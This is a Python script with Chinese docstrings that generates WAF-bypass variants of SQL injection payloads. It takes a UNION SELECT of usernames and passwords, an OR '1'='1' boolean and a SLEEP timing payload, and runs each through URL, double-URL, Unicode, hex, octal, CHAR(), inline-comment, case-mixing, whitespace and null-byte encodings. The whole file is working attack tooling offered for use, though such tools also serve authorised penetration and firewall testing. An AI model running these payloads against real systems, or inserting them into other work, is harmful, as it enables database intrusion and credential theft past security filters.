"""encoding_bypass.py - 编码绕过集合

针对不同 WAF 的编码类绕过：URL 编码、双重编码、Unicode、十六进制、八进制、
注释符、等价字符替换、HTTP 参数污染。
"""
from __future__ import annotations

import urllib.parse
from typing import List, Dict

# 原始基准 payload
BASE_UNION = "' UNION SELECT username,password FROM users-- -"
BASE_BOOL = "' OR '1'='1"
BASE_SLEEP = "' AND SLEEP(5)-- -"


def _urlencode(s: str, safe: str = "") -> str:
    return urllib.parse.quote(s, safe=safe)


def url_encode(payload: str) -> str:
    """标准 URL 编码（空格->%20，单引号->%27）。"""
    return _urlencode(payload)


def double_url_encode(payload: str) -> str:
    """双重 URL 编码。"""
    return _urlencode(_urlencode(payload))


def url_encode_full(payload: str) -> str:
    """全字符 URL 编码（连字母也编码）。"""
    return "".join(f"%{ord(c):02X}" for c in payload)


def unicode_encode(payload: str) -> str:
    """Unicode 全角/等价字符替换（绕过基于 ASCII 的匹配）。"""
    table = {
        "'": "%u0027",
        '"': "%u0022",
        " ": "%u0020",
        "=": "%u003d",
        "<": "%u003c",
        ">": "%u003e",
        ";": "%u003b",
    }
    return "".join(table.get(c, c) for c in payload)


def hex_encode(payload: str) -> str:
    """十六进制编码整个字符串（MySQL 0x 语法）。"""
    return "0x" + payload.encode("utf-8").hex()


def hex_encode_parts(payload: str) -> str:
    """仅对字符串字面量做十六进制编码，保留 SQL 关键字。"""
    import re
    def repl(m):
        return "0x" + m.group(1).encode().hex()
    return re.sub(r"'([^']*)'", repl, payload)


def octal_encode(payload: str) -> str:
    """八进制编码（MySQL 反斜杠八进制 \\141 形式，用于字符串字面量）。"""
    import re
    def repl(m):
        return "".join(f"\\{oct(ord(c))[2:]}" for c in m.group(1))
    return re.sub(r"'([^']*)'", repl, payload)


def char_encode(payload: str) -> str:
    """CHAR() 拼接编码（MySQL）。"""
    import re
    def repl(m):
        return "CONCAT(" + ",".join(f"CHAR({ord(c)})" for c in m.group(1)) + ")"
    return re.sub(r"'([^']*)'", repl, payload)


def comment_inline(payload: str) -> str:
    """关键字内联注释（SEL/**/ECT）。"""
    for kw in ("SELECT", "UNION", "FROM", "WHERE", "AND", "OR", "SLEEP", "BENCHMARK", "INSERT", "UPDATE", "DELETE"):
        if kw in payload.upper():
            payload = payload.replace(kw, kw[:len(kw)//2] + "/**/" + kw[len(kw)//2:], 1)
    return payload


def case_mix(payload: str) -> str:
    """大小写交替混合（偶数位大写，奇数位小写）。"""
    out = []
    for i, c in enumerate(payload):
        if c.isalpha():
            out.append(c.upper() if i % 2 == 0 else c.lower())
        else:
            out.append(c)
    return "".join(out)


def whitespace_alt(payload: str) -> str:
    """空白替换（%09 %0a %0b %0c %0d /**/ 交替）。"""
    import itertools
    alts = itertools.cycle(["\t", "\n", "\v", "\f", "\r", "/**/"])
    return "".join(next(alts) if c == " " else c for c in payload)


def null_byte(payload: str) -> str:
    """空字节注入（绕过部分 WAF 的字符串截断）。"""
    return payload.replace(" ", "%00")


def build_encoding_payloads() -> List[Dict]:
    """生成编码绕过 payload 列表。"""
    samples = [BASE_UNION, BASE_BOOL, BASE_SLEEP]
    result: List[Dict] = []
    funcs = [
        ("url_encode", url_encode, "标准 URL 编码"),
        ("double_url_encode", double_url_encode, "双重 URL 编码"),
        ("url_encode_full", url_encode_full, "全字符 URL 编码"),
        ("unicode_encode", unicode_encode, "Unicode %u 编码"),
        ("hex_encode", hex_encode, "十六进制 0x"),
        ("hex_encode_parts", hex_encode_parts, "字符串字面量十六进制"),
        ("octal_encode", octal_encode, "八进制 \\ooo"),
        ("char_encode", char_encode, "CHAR() 拼接"),
        ("comment_inline", comment_inline, "内联注释"),
        ("case_mix", case_mix, "大小写混合"),
        ("whitespace_alt", whitespace_alt, "空白替换"),
        ("null_byte", null_byte, "空字节注入"),
    ]
    for sample in samples:
        for name, fn, desc in funcs:
            result.append({
                "technique": "encoding",
                "name": name,
                "description": desc,
                "original": sample,
                "payload": fn(sample),
            })
    return result


if __name__ == "__main__":
    for p in build_encoding_payloads():
        print(f"[{p['name']}] {p['payload']}")
